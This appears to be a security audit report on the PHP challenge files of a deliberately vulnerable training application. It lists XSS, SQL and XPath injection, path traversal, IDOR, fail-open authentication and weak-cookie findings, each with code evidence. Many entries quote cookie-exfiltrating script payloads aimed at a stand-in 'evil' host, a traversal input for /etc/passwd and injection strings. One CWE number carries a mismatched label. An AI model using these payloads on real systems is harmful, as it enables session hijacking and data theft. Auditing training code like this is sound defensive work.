
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unsanitized `$_POST['user']` and `$_POST['resource']`
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` is interpolated directly into an HTML string that is appended to `$this->htmlContent` and rendered, with no HTML-encoding. An attacker can submit `user` containing `<script>document.location='//evil/?c='+document.cookie</script>` (or an `<img onerror=...>` payload) to execute arbitrary JavaScript in the context of the application, enabling session hijacking, CSRF token theft, or defacement of the page. `$resource` (line 69, used at line 74) is likewise attacker-controlled and reflected unescaped.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on delete action (business layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-805 (Improper Access Control — Authorization Bypass)
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {
        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" action is intended to be available only to admins, but the server-side handler never verifies the logged-in user's role before performing the deletion. Any authenticated user (e.g., an employee) can submit a forged POST request with `action=Delete` and an arbitrary `user` id to delete other users' records. The role check at line 100 only marks the lesson complete; it does not block the deletion at line 104.

### [HIGH] Missing authorization on user profile view — access to sensitive data of other users
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639 (Authorization Bypass on ID of User-Controlled Key)
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```php
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` renders sensitive details (salary, credit card number, card limit) of whatever `user` id is supplied in the POST request, without checking that the requester is authorized to view that user's data. Even employees, whose UI only offers their own profile, can tamper the `user` POST parameter to enumerate and view any other employee's, manager's, or admin's confidential information (IDOR).

### [MEDIUM] Plaintext password storage and hardcoded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267, 305-322`
- **CWE**: CWE-256 (Unprotected Storage of Credentials) / CWE-798 (Hardcoded Credentials)
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
```
('employee', 'Larry', 'Stooge', 'larry', ...
('admin', 'John', 'Wayne', 'john', ...
```
- **Explanation**: Passwords are stored and compared in plaintext (no hashing such as `password_hash()`/`password_verify()`). Any read of the users table (e.g., via the View IDOR above or a SQL leak) exposes every account's credentials, and the credentials are predictable/hardcoded in the seed data.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception / missing parameter
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path)
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
```
- **Explanation**: The session credential is saved *before* validation. If the credential check throws an exception (e.g., `$_POST['password']` is absent, triggering a PHP notice/error that surfaces as an exception under the framework's error handler, or any other error during comparison), the `catch` block runs instead of deleting the session — so the session data persists and the subsequent `getSessionData()` call treats the attacker as logged in without any valid credentials. An attacker simply omits the `password` parameter (or otherwise forces an error in the check) to bypass authentication entirely.

### [MEDIUM] Reflected XSS in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes from `$_POST['username']` (line 76) and is echoed into the HTML without `htmlspecialchars()` or any other encoding. An attacker can submit a username like `<script>document.location='//evil/?c='+document.cookie</script>`; the session is saved, the welcome page renders the payload, and any user who views/loads that page executes attacker-controlled JavaScript (session theft, defacement, drive-by attacks).

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken access control — unauthenticated access to admin configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-285 / CWE-425 (Direct Request / Forced Browsing)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
```php
private function showConfig()
{
    $this->removeHTMLContent();
    $this->htmlContent .= "<h4>Welcome to the configuration page. You can reset the admin password</h4>";
}
```
- **Explanation**: The configuration page is exposed at a guessable URL path (`.../conf`) with no authentication or authorization check whatsoever — any user (or unauthenticated attacker) who requests the URL directly reaches the admin configuration page, bypassing the intended UI navigation. This is the classic "forced browsing" flaw: security by obscurity of the URL only. An attacker can enumerate/brute-force the path and reach privileged functionality (here, an admin password reset interface), causing a full authorization bypass. (Note: this appears to be an intentionally vulnerable training lesson; if deployed as part of a real application, the config endpoint must be protected by an explicit authentication/authorization check rather than relying on URL secrecy.)

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped POST data in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into HTML without `htmlspecialchars()` (unlike the comparison on line 73, the echoed value is attacker-controlled input). A request with `username=<script>document.location='http://evil/?c='+document.cookie</script>` (or any payload such as `<img src=x onerror=...>`) will execute attacker-supplied JavaScript in the victim's browser when the "successful" response is rendered, enabling session hijacking, credential theft, or CSRF against the application.

### [LOW] Hardcoded credential in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: A plaintext password is hardcoded in the source. Anyone with access to the repository or source code (including via source disclosure/path traversal elsewhere) learns the valid credential, bypassing the authentication check entirely. Secrets should be stored outside the codebase and only hashed, never recoverable in plaintext.

## challenges/single/HTTPOnly/index.php

### [LOW] Session-like cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: A cookie whose value mimics a session identifier (`SESSION-123456678`) is set with the `httponly` parameter explicitly set to `false`. Any XSS in the application (or in any other page on the same origin) can read the cookie via `document.cookie` and exfiltrate it. While this is the intentional teaching point of the lesson and the value is not a real session token, as written the code establishes the insecure pattern; if reused with real session data it directly enables session theft via XSS.

### [LOW] Lesson completion can be forged without solving the challenge
- **File**: `challenges/single/HTTPOnly/index.php:81-83`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: Completion of the lesson is granted based solely on a client-supplied POST parameter with no verification that the user actually performed the exercise (e.g., toggling the HttpOnly cookie). Any user can send `POST ... success=1` directly (including cross-site, since no anti-CSRF token is validated) to mark the lesson as completed, bypassing the intended learning/progress control.

## challenges/single/HiddenFields/index.php

### [HIGH] Price tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Modification of Assumed-Immutable Data) / CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
...
if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is transmitted from the client (hidden form field) and trusted by the server. An attacker intercepts the request (proxy) and sets `price` to an arbitrary value (e.g., `1`), causing the product to be charged at a forged price while the server marks the action as legitimate (`setCompleted(true)` when `price < 3000`). Impact: e-commerce price manipulation / financial loss. The price must be validated server-side against a server-side catalog of product prices.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);
...
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is URL-decoded and concatenated into the HTML response without any escaping (no `htmlspecialchars`). An attacker can submit a payload such as `<script>document.location='//evil.com/?c='+document.cookie</script>` and any user who triggers that request (e.g., via a crafted form or link that auto-submits the POST) will have arbitrary attacker-controlled JavaScript execute in the context of the application, enabling session hijacking or credential theft. Note the code even deliberately injects `<br>` tags, confirming the value is treated as raw HTML.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via unsanitized `$_POST['station']` concatenation
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `getWeatherInfo()` is called at line 106 with the raw user-supplied `$_POST['station']`, which is concatenated directly into the SQL query without parameterization, type casting, or escaping. An attacker can inject arbitrary SQL (e.g., `101 OR 1=1`, or stacked/union-based payloads depending on the `\jf::SQL` wrapper), allowing them to read arbitrary database contents or manipulate query behavior. Reflected query output is rendered into the page at lines 109–116, so UNION-based data exfiltration is directly displayed to the attacker. This is intentional for the lesson, but it is nonetheless a real, exploitable injection point in the code as written.

### [LOW] Reflected input echoed into HTML without encoding (XSS)
- **File**: `challenges/single/NumericSQLInjection/index.php:88-89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated into the HTML response without `htmlspecialchars()`. If the injection string can contain characters that survive the SQL context (e.g., via error-based or crafted payloads, or when the SQL query fails before execution), attacker-controlled script can be reflected into the page, enabling reflected XSS against users who submit or are tricked into submitting crafted requests.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal via unsanitized `file` POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly to the allowed directory with no validation or canonicalization (no `basename()`, `realpath()` check, or allowlist). An attacker can POST `file=../../../../etc/passwd` (or any absolute path such as `/etc/passwd`, since concatenation `$allowedDir."/etc/passwd"` still resolves) to read arbitrary files readable by the web server user. The only check is `file_exists()`, which does not restrict traversal; the `strpos($fileName, "/")` check on line 95 only marks the lesson complete and does not block the read.

### [MEDIUM] Reflected XSS via `file` parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed into the HTML response without `htmlspecialchars()` encoding. A request with `file=<script>...</script>` (adjusted so `file_exists()` fails or using a value that passes the check, e.g. `x"><script>alert(1)</script>`) results in script injection reflected in the page, enabling session hijacking or content spoofing against authenticated lesson users.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unsanitized email content echoed to page
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
...
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: User-supplied `$_POST['content']` is stored in the session and later appended directly into `$this->htmlContent` without any HTML encoding. An attacker submits `<script>document.location='//evil.com/?c='+document.cookie</script>` as the email content in Stage 1; it persists in the session and executes as JavaScript whenever Stage 2 is rendered, enabling session hijacking or arbitrary actions on behalf of the victim.

### [LOW] Hardcoded credentials in source
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Plaintext credentials are embedded in source (also leaked in hints at line 67), allowing anyone reading the code to bypass the login stage. Low severity here since it is a deliberately scripted lesson credential, but hardcoded secrets are a concrete weakness.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak authentication cookie using trivially reversible encoding instead of cryptographic signing
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-327 / CWE-347
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The authentication cookie is only obfuscated by incrementing each character by one and reversing the string — no keyed hash, MAC, or encryption is used. The "salt" is the hardcoded constant `12345` (line 35), so an attacker who knows or guesses a username can forge a valid session cookie for any account, including `alice` (line 95) who never even logs in. For example, cookie for `webgoat` is `strrev("webgoat12345")` with each char +1 — trivially computed offline. This is complete authentication bypass / session forgery.

### [LOW] Hardcoded credentials and salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: Valid usernames, passwords (equal to the usernames, lines 71/74), and the cookie salt are hardcoded in source. Anyone with access to the code (or the open-source repository) can log in or forge cookies for all accounts, including the privileged `alice` account.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath expression without sanitization. An attacker can submit a payload like `username=' or '1'='1` (with any password) to break out of the predicate and match all employees, bypassing authentication and disclosing sensitive data (login IDs, account numbers, salaries) rendered in the response. Use an XPath query with bound parameters (e.g., `XSLT/XPath with xpath_register_php_functions` or strict input validation/allowlists) instead of string interpolation.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unescaped `pin` echoed into HTML
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];
if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The user-supplied `$_POST['pin']` is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a request (e.g., a link/form auto-submitting `pin=<script>document.location='http://evil/?c='+document.cookie</script>`) and trick a victim into submitting it; the injected script executes in the victim's browser in the application's origin, enabling cookie/session theft (the lesson hints even reference the JSESSIONID cookie) and arbitrary actions on behalf of the user. While this is an intentional XSS teaching exercise, the reflected injection is a genuine exploitable cross-site scripting flaw in the code as written.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied message text (line 65, `addMessage($_POST['message'])`) is stored in the database and later echoed into the HTML page without `htmlspecialchars()` or any output encoding. An attacker submits a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is persisted (stored XSS) and executed in the browser of every user who views the lesson page, enabling session hijacking, credential theft, or defacement. Note that while this is an intentional XSS training challenge, the reflected sink is a real exploitable injection point.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored Cross-Site Scripting via unescaped user message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` is passed to `addMessage()` without any output encoding or sanitization, and is later rendered into the lesson's HTML content. An attacker can submit a message containing JavaScript (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>`), which executes in the browser of any user viewing the page, enabling session hijacking, cookie theft, or defacement. Even if the server-side injection is partially blocked, the lesson page (by design) renders the `#` fragment into the DOM, allowing DOM-based XSS via a crafted URL fragment that is never escaped.
